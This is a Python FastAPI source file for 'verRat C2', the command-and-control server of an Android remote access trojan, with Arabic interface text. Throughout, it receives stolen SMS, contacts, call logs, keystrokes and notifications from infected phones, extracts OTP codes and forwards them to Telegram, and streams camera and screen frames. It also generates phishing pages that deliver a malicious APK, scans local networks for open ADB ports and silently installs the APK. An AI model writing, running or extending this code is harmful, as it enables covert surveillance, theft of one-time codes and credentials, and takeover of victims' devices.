import asyncio
import datetime
import json
import os
import random
import re
import string
import subprocess
from pathlib import Path
from typing import Dict, Optional

import aiofiles
from fastapi import (
    Cookie, Depends, FastAPI, Form, HTTPException,
    Request, Response, UploadFile, WebSocket, WebSocketDisconnect
)
from fastapi.middleware.cors import CORSMiddleware
from fastapi.responses import HTMLResponse, JSONResponse, RedirectResponse, FileResponse
from fastapi.staticfiles import StaticFiles
from fastapi.templating import Jinja2Templates
from sqlalchemy.orm import Session

from auth import login_user, require_auth, require_admin, decode_token
from database import (
    init_db, get_db, Device, CommandQueue, SmsRecord, ContactRecord,
    CallRecord, KeylogRecord, NotifRecord, PhishingPage, AuditLog
)
from phishing import TEMPLATES, render as render_phishing
from telegram_bot import send_notification

# ── init ──────────────────────────────────────────────────────────────────────────────
app = FastAPI(title="verRat C2")
init_db()

# FIX: allow requests from the Android WebView panel (usesCleartextTraffic)
app.add_middleware(
    CORSMiddleware,
    allow_origins=["*"],
    allow_credentials=True,
    allow_methods=["*"],
    allow_headers=["*"],
)

STATIC_DIR   = Path(__file__).parent / "static"
UPLOAD_DIR   = Path("/app/uploads")
PHISHING_DIR = Path("/app/phishing")
STATIC_DIR.mkdir(exist_ok=True)
UPLOAD_DIR.mkdir(exist_ok=True)
PHISHING_DIR.mkdir(exist_ok=True)

app.mount("/static",  StaticFiles(directory=STATIC_DIR), name="static")
app.mount("/uploads", StaticFiles(directory=UPLOAD_DIR), name="uploads")
templates = Jinja2Templates(directory=Path(__file__).parent / "templates")

# ── in-memory state ─────────────────────────────────────────────────────────────────
bot_sockets:   Dict[str, WebSocket] = {}
panel_sockets: list                  = []


async def broadcast_panels(msg: dict):
    dead = []
    for ws in panel_sockets:
        try:
            await ws.send_json(msg)
        except Exception:
            dead.append(ws)
    for ws in dead:
        try: panel_sockets.remove(ws)
        except ValueError: pass


def random_slug(n=8):
    return "".join(random.choices(string.ascii_lowercase + string.digits, k=n))


async def audit(db: Session, user: str, action: str, detail: str = ""):
    db.add(AuditLog(user=user, action=action, detail=detail))
    db.commit()

# ── auth ─────────────────────────────────────────────────────────────────────────────
@app.get("/login", response_class=HTMLResponse)
async def login_page(request: Request):
    return templates.TemplateResponse("login.html", {"request": request})


@app.post("/login")
async def do_login(
    response: Response,
    username: str = Form(...),
    password: str = Form(...),
    db: Session = Depends(get_db)
):
    token = login_user(username, password)
    if not token:
        return templates.TemplateResponse(
            "login.html", {"request": {}, "error": "بيانات خاطئة"})
    db.add(AuditLog(user=username, action="login", detail="success"))
    db.commit()
    resp = RedirectResponse("/", status_code=302)
    resp.set_cookie("token", token, httponly=True, samesite="lax")
    return resp


@app.get("/logout")
async def logout():
    resp = RedirectResponse("/login", status_code=302)
    resp.delete_cookie("token")
    return resp

# ── dashboard ──────────────────────────────────────────────────────────────────────
# FIX: removed duplicate @app.get("/") at bottom of file that caused route conflict
@app.get("/", response_class=HTMLResponse)
async def dashboard(request: Request, user=Depends(require_auth), db: Session = Depends(get_db)):
    devices = db.query(Device).order_by(Device.last_seen.desc()).all()
    return templates.TemplateResponse("dashboard.html", {
        "request": request, "devices": devices, "user": user
    })

# ── API — devices ───────────────────────────────────────────────────────────────────
@app.get("/api/bots")
async def api_bots(user=Depends(require_auth), db: Session = Depends(get_db)):
    devices = db.query(Device).all()
    return [
        {
            "bot_id":      d.bot_id,
            "model":       d.model or "",
            "manufacturer":d.manufacturer or "",  # FIX: was missing, caused KeyError in panel
            "is_online":   d.is_online,
            "battery":     d.battery or 0,
            "is_rooted":   d.is_rooted or False,
            "lat":         d.lat,
            "lng":         d.lng,
            "last_seen":   str(d.last_seen or "")
        }
        for d in devices
    ]


@app.get("/api/bot/{bot_id}/data")
async def bot_data(
    bot_id: str, dtype: str,
    user=Depends(require_auth), db: Session = Depends(get_db)
):
    if dtype == "sms":
        rows = db.query(SmsRecord).filter_by(bot_id=bot_id).limit(500).all()
        return [{"address": r.address, "body": r.body, "date": r.date, "type": r.type} for r in rows]
    if dtype == "contacts":
        rows = db.query(ContactRecord).filter_by(bot_id=bot_id).limit(500).all()
        return [{"name": r.name, "phone": r.phone} for r in rows]
    if dtype == "calls":
        rows = db.query(CallRecord).filter_by(bot_id=bot_id).limit(500).all()
        return [{"number": r.number, "name": r.name, "duration": r.duration,
                 "type": r.type, "date": r.date} for r in rows]
    if dtype == "keylogs":
        rows = db.query(KeylogRecord).filter_by(bot_id=bot_id)\
                 .order_by(KeylogRecord.timestamp.desc()).limit(200).all()
        return [{"app": r.app_name, "text": r.text, "time": str(r.timestamp)} for r in rows]
    if dtype == "notifications":
        rows = db.query(NotifRecord).filter_by(bot_id=bot_id)\
                 .order_by(NotifRecord.timestamp.desc()).limit(200).all()
        return [{"app": r.app, "title": r.title, "body": r.body,
                 "is_otp": r.is_otp, "otp": r.otp_code, "time": str(r.timestamp)} for r in rows]
    return []


@app.post("/api/bot/{bot_id}/command")
async def send_command(
    bot_id: str, request: Request,
    user=Depends(require_auth), db: Session = Depends(get_db)
):
    body     = await request.json()
    cmd_type = body.get("type", "ping")
    payload  = {k: v for k, v in body.items() if k != "type"}
    record   = CommandQueue(bot_id=bot_id, cmd_type=cmd_type,
                            payload=json.dumps(payload))
    db.add(record)
    db.commit()
    # deliver immediately if device is online
    ws = bot_sockets.get(bot_id)
    delivered = False
    if ws:
        try:
            await ws.send_text(json.dumps({"type": cmd_type, **payload}))
            record.status = "sent"
            db.commit()
            delivered = True
        except Exception:
            pass
    await audit(db, user["sub"], "command", f"{bot_id}:{cmd_type}")
    return {"queued": True, "delivered": delivered}

# ── API — phishing ───────────────────────────────────────────────────────────────────
@app.get("/api/phishing")
async def list_phishing(user=Depends(require_auth), db: Session = Depends(get_db)):
    rows = db.query(PhishingPage).all()
    return [{"id": r.id, "slug": r.slug, "template": r.template,
             "title": r.title, "visits": r.visits, "downloads": r.downloads} for r in rows]


@app.post("/api/phishing")
async def create_phishing(
    request: Request, user=Depends(require_admin), db: Session = Depends(get_db)
):
    body     = await request.json()
    template = body.get("template", "update")
    title    = body.get("title", "صفحة تصيد")
    apk_url  = body.get("apk_url", "/uploads/verrat.apk")
    slug     = random_slug()
    html     = render_phishing(template, slug, apk_url)
    out_file = PHISHING_DIR / f"{slug}.html"
    out_file.write_text(html, encoding="utf-8")
    record   = PhishingPage(slug=slug, template=template, title=title)
    db.add(record)
    db.commit()
    await audit(db, user["sub"], "phishing_create", slug)
    return {"slug": slug, "url": f"/ph/{slug}"}


@app.get("/ph/{slug}", response_class=HTMLResponse)
async def serve_phishing(slug: str, db: Session = Depends(get_db)):
    page = db.query(PhishingPage).filter_by(slug=slug).first()
    if not page:
        raise HTTPException(status_code=404)
    page.visits += 1
    db.commit()
    html_file = PHISHING_DIR / f"{slug}.html"
    if html_file.exists():
        return HTMLResponse(html_file.read_text(encoding="utf-8"))
    raise HTTPException(status_code=404)


@app.get("/ph/dl/{slug}")
async def phishing_download(slug: str, db: Session = Depends(get_db)):
    page = db.query(PhishingPage).filter_by(slug=slug).first()
    if page:
        page.downloads += 1
        db.commit()
    return {"ok": True}

# ── API — LAN / ADB ────────────────────────────────────────────────────────────────────
@app.post("/api/scan_lan")
async def scan_lan(request: Request, user=Depends(require_admin)):
    body = await request.json()
    cidr = body.get("cidr", "192.168.1.0/24")
    results = []
    try:
        import ipaddress
        import socket
        import concurrent.futures
        network = ipaddress.ip_network(cidr, strict=False)
        def check(ip):
            try:
                s = socket.create_connection((str(ip), 5555), timeout=0.5)
                s.close()
                return str(ip)
            except Exception:
                return None
        with concurrent.futures.ThreadPoolExecutor(max_workers=128) as ex:
            futs = [ex.submit(check, ip) for ip in network.hosts()]
            for f in concurrent.futures.as_completed(futs):
                r = f.result()
                if r:
                    results.append({"ip": r, "port": 5555, "adb_open": True})
    except Exception as e:
        return {"error": str(e)}
    return {"found": results}


@app.post("/api/adb_install")
async def adb_install(request: Request, user=Depends(require_admin)):
    body   = await request.json()
    target = body.get("ip")
    apk    = body.get("apk", "/app/uploads/verrat.apk")
    if not target:
        raise HTTPException(400, "ip required")
    try:
        r1 = subprocess.run(
            ["adb", "connect", f"{target}:5555"],
            capture_output=True, text=True, timeout=10)
        r2 = subprocess.run(
            ["adb", "-s", f"{target}:5555", "install", "-r", apk],
            capture_output=True, text=True, timeout=60)
        return {
            "connect": r1.stdout.strip(),
            "install": r2.stdout.strip() or r2.stderr.strip()
        }
    except FileNotFoundError:
        return {"error": "adb not found on server. Install android-tools-adb."}
    except Exception as e:
        return {"error": str(e)}

# ── API — APK upload ────────────────────────────────────────────────────────────────────
@app.post("/api/upload_apk")
async def upload_apk(file: UploadFile, user=Depends(require_admin)):
    dest = UPLOAD_DIR / "verrat.apk"
    async with aiofiles.open(dest, "wb") as f:
        await f.write(await file.read())
    return {"url": "/uploads/verrat.apk"}

# ── WebSocket — panel ───────────────────────────────────────────────────────────────────
@app.websocket("/ws/panel")
async def ws_panel(ws: WebSocket, token: Optional[str] = Cookie(default=None)):
    if not token or not decode_token(token):
        await ws.close(code=4001)
        return
    await ws.accept()
    panel_sockets.append(ws)
    try:
        while True:
            await ws.receive_text()   # keepalive ping from browser
    except WebSocketDisconnect:
        try: panel_sockets.remove(ws)
        except ValueError: pass

# ── WebSocket — bot ──────────────────────────────────────────────────────────────────────
@app.websocket("/ws/bot/{bot_id}")
async def ws_bot(ws: WebSocket, bot_id: str):
    await ws.accept()
    bot_sockets[bot_id] = ws
    db = next(get_db())
    client_ip = ws.client.host if ws.client else "unknown"

    device = db.query(Device).filter_by(bot_id=bot_id).first()
    if not device:
        device = Device(bot_id=bot_id, ip=client_ip)
        db.add(device)
    device.is_online = True
    device.last_seen = datetime.datetime.utcnow()
    device.ip = client_ip
    db.commit()

    # flush pending commands
    pending = db.query(CommandQueue).filter_by(bot_id=bot_id, status="pending").all()
    for cmd in pending:
        try:
            payload = json.loads(cmd.payload)
            await ws.send_text(json.dumps({"type": cmd.cmd_type, **payload}))
            cmd.status = "sent"
            db.commit()
        except Exception:
            break

    await send_notification(
        f"📱 جهاز جديد متصل\n{device.model or bot_id} ({client_ip})")
    await broadcast_panels({"event": "device_online", "bot_id": bot_id, "ip": client_ip})

    try:
        while True:
            raw  = await ws.receive_text()
            data = json.loads(raw)
            dtype = data.get("type")
            device.last_seen = datetime.datetime.utcnow()
            db.commit()

            if cmd_id := data.get("ack"):
                cmd_rec = db.query(CommandQueue).filter_by(id=cmd_id).first()
                if cmd_rec:
                    cmd_rec.status   = "acked"
                    cmd_rec.acked_at = datetime.datetime.utcnow()
                    db.commit()

            if dtype == "device_info":
                device.model        = data.get("model",        device.model)
                device.manufacturer = data.get("manufacturer", "")
                device.version      = data.get("version",      "")
                device.android_id   = data.get("android_id",   "")
                device.battery      = data.get("battery",       0)
                device.is_rooted    = data.get("is_rooted",   False)
                db.commit()
                await broadcast_panels({"event": "device_info", "bot_id": bot_id, **data})

            elif dtype == "location":
                device.lat = data.get("lat")
                device.lng = data.get("lng")
                db.commit()
                await broadcast_panels({"event": "location", "bot_id": bot_id,
                                        "lat": device.lat, "lng": device.lng})

            elif dtype == "sms":
                for m in data.get("data", []):
                    exists = db.query(SmsRecord).filter_by(
                        bot_id=bot_id, address=m.get("address"),
                        date=m.get("date")).first()
                    if not exists:
                        db.add(SmsRecord(bot_id=bot_id, **m))
                db.commit()

            elif dtype == "contacts":
                for c in data.get("data", []):
                    exists = db.query(ContactRecord).filter_by(
                        bot_id=bot_id, phone=c.get("phone")).first()
                    if not exists:
                        db.add(ContactRecord(bot_id=bot_id, **c))
                db.commit()

            elif dtype == "calls":
                for c in data.get("data", []):
                    db.add(CallRecord(bot_id=bot_id, **c))
                db.commit()

            elif dtype == "keylog":
                db.add(KeylogRecord(
                    bot_id=bot_id,
                    app_name=data.get("app", ""),
                    text=data.get("text", "")))
                db.commit()

            elif dtype == "notification":
                body_text = data.get("body", "")
                otp_match = re.search(r"\b\d{4,8}\b", body_text)
                otp_code  = otp_match.group() if otp_match else None
                is_otp    = bool(otp_code)
                db.add(NotifRecord(
                    bot_id=bot_id,
                    app=data.get("app", ""),
                    title=data.get("title", ""),
                    body=body_text,
                    is_otp=is_otp,
                    otp_code=otp_code))
                db.commit()
                if is_otp:
                    await send_notification(
                        f"🔑 OTP مكتشف!\n{data.get('app','')}\nكود: {otp_code}")
                await broadcast_panels(
                    {"event": "notification", "bot_id": bot_id, **data, "otp": otp_code})

            elif dtype == "camera_frame":
                await broadcast_panels(
                    {"event": "camera_frame", "bot_id": bot_id,
                     "frame": data.get("frame")})

            elif dtype == "screen_frame":
                await broadcast_panels(
                    {"event": "screen_frame", "bot_id": bot_id,
                     "frame": data.get("frame")})

            elif dtype == "file_list":
                await broadcast_panels(
                    {"event": "file_list", "bot_id": bot_id,
                     "path": data.get("path"), "data": data.get("data")})

            elif dtype == "file":
                import base64
                name      = data.get("name", "file")
                raw_bytes = base64.b64decode(data.get("data", ""))
                dest      = UPLOAD_DIR / f"{bot_id}_{name}"
                dest.write_bytes(raw_bytes)
                await broadcast_panels(
                    {"event": "file_ready", "bot_id": bot_id,
                     "name": name, "url": f"/uploads/{bot_id}_{name}"})

            elif dtype == "nearby":
                await broadcast_panels(
                    {"event": "nearby", "bot_id": bot_id,
                     "data": data.get("data")})

            elif dtype == "pong":
                pass  # keepalive response

    except (WebSocketDisconnect, Exception):
        pass
    finally:
        bot_sockets.pop(bot_id, None)
        try:
            device.is_online = False
            db.commit()
        except Exception:
            pass
        finally:
            db.close()
        await broadcast_panels({"event": "device_offline", "bot_id": bot_id})
